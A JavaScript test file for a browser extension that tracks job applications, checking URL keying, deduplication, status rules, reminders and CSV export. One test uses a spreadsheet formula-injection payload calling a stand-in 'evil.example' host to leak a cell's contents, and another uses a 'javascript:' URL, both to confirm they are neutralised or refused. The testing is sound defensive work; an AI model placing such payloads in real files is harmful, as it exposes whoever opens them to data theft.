// The application tracker's storage rules: one entry per job page however often it is filled,
// an advert's title beats a page title and never the reverse, a status never moves back on
// its own, and the list stays bounded.

import { test, beforeEach } from 'node:test';
import assert from 'node:assert/strict';

const mem = {};
globalThis.chrome = {
  storage: {
    local: {
      get: async (k) => (k in mem ? { [k]: structuredClone(mem[k]) } : {}),
      set: async (o) => Object.assign(mem, structuredClone(o)),
      remove: async (k) => delete mem[k],
    },
  },
};
const apps = await import('../src/shared/applications.js');

beforeEach(() => {
  for (const k of Object.keys(mem)) delete mem[k];
});

test('a job page is keyed without what varies between visits', () => {
  const k = apps.applicationKey;
  assert.equal(
    k('https://fr.indeed.com/viewjob?jk=abc123&from=serp&utm_source=x'),
    'fr.indeed.com/viewjob?jk=abc123',
  );
  assert.equal(
    k('https://candidat.francetravail.fr/offres/recherche/detail/186XYZ/#postuler'),
    'candidat.francetravail.fr/offres/recherche/detail/186XYZ',
  );
  assert.equal(k('https://www.linkedin.com/jobs/view/4012/?trk=abc'), 'www.linkedin.com/jobs/view/4012');
  assert.equal(k('chrome://extensions'), null);
  assert.equal(k('not a url'), null);
});

test('filling the same page twice updates one entry', async () => {
  const url = 'https://jobs.example.org/apply/42?utm_campaign=x';
  const a = await apps.recordApplication({ url, title: 'Page', fields: 3 });
  const b = await apps.recordApplication({
    url: 'https://jobs.example.org/apply/42',
    title: 'Page',
    fields: 5,
  });
  assert.equal(a.id, b.id);
  assert.equal((await apps.listApplications()).length, 1);
  assert.equal(b.fields, 5);
});

test("an advert's title replaces a page title, and a later page title does not erase it", async () => {
  const url = 'https://jobs.example.org/apply/7';
  await apps.recordApplication({ url, title: 'Postuler - Example', fields: 2 });
  await apps.recordApplication({
    url,
    title: 'Cheffe de projet',
    company: 'Example SA',
    fromAdvert: true,
    fields: 2,
  });
  const after = await apps.recordApplication({ url, title: 'Étape 2', company: '', fields: 4 });
  assert.equal(after.title, 'Cheffe de projet');
  assert.equal(after.company, 'Example SA');
});

test('a new fill never moves a status back', async () => {
  const url = 'https://jobs.example.org/apply/9';
  const a = await apps.recordApplication({ url, title: 'X', fields: 1 });
  await apps.updateApplication(a.id, { status: 'interview' });
  const again = await apps.recordApplication({ url, title: 'X', fields: 1 });
  assert.equal(again.status, 'interview');
  assert.equal(await apps.updateApplication(a.id, { status: 'hired-by-magic' }), null);
});

test('the list keeps the most recent activity when it is full', async () => {
  for (let i = 0; i < apps.MAX_APPLICATIONS + 5; i += 1)
    await apps.recordApplication({ url: `https://jobs.example.org/a/${i}`, title: `Job ${i}`, fields: 1 });
  const list = await apps.listApplications();
  assert.equal(list.length, apps.MAX_APPLICATIONS);
  assert.ok(list.some((a) => a.title === `Job ${apps.MAX_APPLICATIONS + 4}`));
});

test('the CSV quotes what needs quoting and opens in Excel as UTF-8', async () => {
  await apps.recordApplication({
    url: 'https://jobs.example.org/a/1',
    title: 'Chargée "digital", Nantes',
    company: 'Ouest',
    fromAdvert: true,
    fields: 1,
  });
  const csv = apps.applicationsCsv(await apps.listApplications(), {
    columns: ['Poste', 'Entreprise', 'Site', 'Lien', 'Statut', 'Remplie', 'Maj', 'CV', 'Note'],
    status: { filled: 'Remplie' },
  });
  assert.ok(csv.startsWith('﻿"Poste"'));
  assert.match(csv, /"Chargée ""digital"", Nantes","Ouest","jobs.example.org"/);
  assert.match(csv, /"Remplie"/);
});

test('a page title a spreadsheet would run as a formula is exported as text', async () => {
  for (const [i, title] of [
    '=HYPERLINK("https://evil.example/?"&B2,"Voir")',
    '+1+1',
    '-2+3',
    '@SUM(A1)',
  ].entries())
    await apps.recordApplication({
      url: `https://jobs.example.org/x/${i}`,
      title,
      fromAdvert: true,
      fields: 1,
    });
  await apps.recordApplication({
    url: 'https://jobs.example.org/y',
    title: 'Data - BI',
    fromAdvert: true,
    fields: 1,
  });
  const csv = apps.applicationsCsv(await apps.listApplications(), {
    columns: ['Poste'],
    status: {},
  });
  const cells = csv
    .split('\n')
    .slice(1, -1)
    .map((row) => row.slice(1, row.indexOf('",')));
  for (const cell of cells) assert.doesNotMatch(cell, /^[=+\-@]/, cell);
  assert.ok(cells.includes(`'=HYPERLINK(""https://evil.example/?""&B2,""Voir"")`));
  assert.ok(cells.includes('Data - BI'), 'a title with a dash inside is left as it is');
});

test('an application added by hand needs a title, and gets a key of its own without an address', async () => {
  assert.equal(await apps.addApplication({ title: '   ' }), null);
  const a = await apps.addApplication({ title: 'Data analyst', company: 'Acme', status: 'interview' });
  assert.equal(a.status, 'interview');
  assert.equal(a.url, '');
  assert.ok(a.key.startsWith('manual:'));
  const b = await apps.addApplication({ title: 'Data analyst', company: 'Acme' });
  assert.notEqual(a.key, b.key, 'two hand-added entries are two applications');
  assert.equal(b.status, 'applied', 'by hand means it was sent, unless said otherwise');
  assert.equal((await apps.listApplications()).length, 2);
});

test('an application added by hand with an address is the one a later fill of that page updates', async () => {
  const url = 'https://jobs.example.org/apply/99?utm_source=mail';
  const added = await apps.addApplication({ title: 'Cheffe de projet', url, status: 'applied' });
  assert.equal(added.host, 'jobs.example.org');
  const again = await apps.addApplication({ title: 'Autre', url: 'https://jobs.example.org/apply/99' });
  assert.equal(again.id, added.id, 'the same page is not added twice');
  const filled = await apps.recordApplication({ url, title: 'Postuler', fields: 4 });
  assert.equal(filled.id, added.id);
  assert.equal(filled.status, 'applied', 'a fill never moves the status back');
  assert.equal(filled.title, 'Cheffe de projet');
  assert.equal((await apps.listApplications()).length, 1);
});

test('an address that is not a web page is refused rather than stored', async () => {
  assert.equal(await apps.addApplication({ title: 'X', url: 'javascript:alert(1)' }), null);
  assert.equal(await apps.addApplication({ title: 'X', url: 'not a url' }), null);
  assert.equal((await apps.listApplications()).length, 0);
});

test('pages filled at the same moment are all recorded', async () => {
  await Promise.all(
    [1, 2, 3].map((n) =>
      apps.recordApplication({ url: `https://jobs.example.org/${n}`, title: `Job ${n}`, fields: 3 }),
    ),
  );
  assert.equal((await apps.listApplications()).length, 3);
});

test('a saved job waits under its own status, and its form moves the same entry on', async () => {
  const url = 'https://jobs.example.org/offres/42';
  const { app, existed } = await apps.saveJob({ url, title: 'Data analyst', fromAdvert: true });
  assert.deepEqual([app.status, app.remind_on, existed], ['saved', null, false]);
  const filled = await apps.recordApplication({ url: `${url}/postuler`, title: 'Étape 1', fields: 4 });
  assert.equal(filled.id, app.id);
  assert.deepEqual([filled.status, filled.title, filled.url], ['filled', 'Data analyst', url]);
  assert.equal((await apps.applicationFor(`${url}/postuler`)).id, app.id);
  await apps.updateApplication(app.id, { status: 'applied' });
  const again = await apps.saveJob({ url, title: 'X' });
  assert.deepEqual([again.existed, again.app.status], [true, 'applied']);
  assert.equal((await apps.listApplications()).length, 1);
});

test('a saved list of jobs does not swallow the jobs under it', async () => {
  await apps.saveJob({ url: 'https://jobs.example.org/offres', title: 'Nos offres' });
  await apps.recordApplication({ url: 'https://jobs.example.org/offres/42', title: 'A', fields: 1 });
  await apps.recordApplication({ url: 'https://jobs.example.org/offres-stage/apply', title: 'B', fields: 1 });
  assert.equal((await apps.listApplications()).length, 3);
});

test('sending sets a reminder a week ahead, an answer clears it, and the user has the last word', async () => {
  const a = await apps.recordApplication({ url: 'https://jobs.example.org/1', title: 'A', fields: 1 });
  assert.equal(a.remind_on, null);
  const sent = await apps.updateApplication(a.id, { status: 'applied' });
  assert.equal(sent.remind_on, apps.localDay(7));
  assert.equal((await apps.updateApplication(a.id, { remind_on: '' })).remind_on, null);
  assert.equal((await apps.updateApplication(a.id, { status: 'applied', note: 'x' })).remind_on, null);
  assert.equal(await apps.updateApplication(a.id, { remind_on: 'demain' }), null);
  await apps.updateApplication(a.id, { remind_on: apps.localDay() });
  assert.equal(await apps.countDue(), 1);
  // Filling the page again keeps the date.
  await apps.recordApplication({ url: 'https://jobs.example.org/1', title: 'A', fields: 2 });
  assert.equal(await apps.countDue(), 1);
  assert.equal((await apps.updateApplication(a.id, { status: 'interview' })).remind_on, null);
  assert.equal(await apps.countDue(), 0);
});

test('a reminder is a day on the calendar, across months and clock changes', () => {
  assert.equal(apps.localDay(7, new Date(2026, 11, 28, 23, 59)), '2027-01-04');
  assert.equal(apps.localDay(7, new Date(2026, 9, 20, 0, 1)), '2026-10-27');
  assert.equal(apps.isDue({ remind_on: '2026-12-23' }, '2026-12-23'), true);
  assert.equal(apps.isDue({ remind_on: '2026-12-24' }, '2026-12-23'), false);
  assert.equal(apps.isDue({}, '2026-12-23'), false);
});
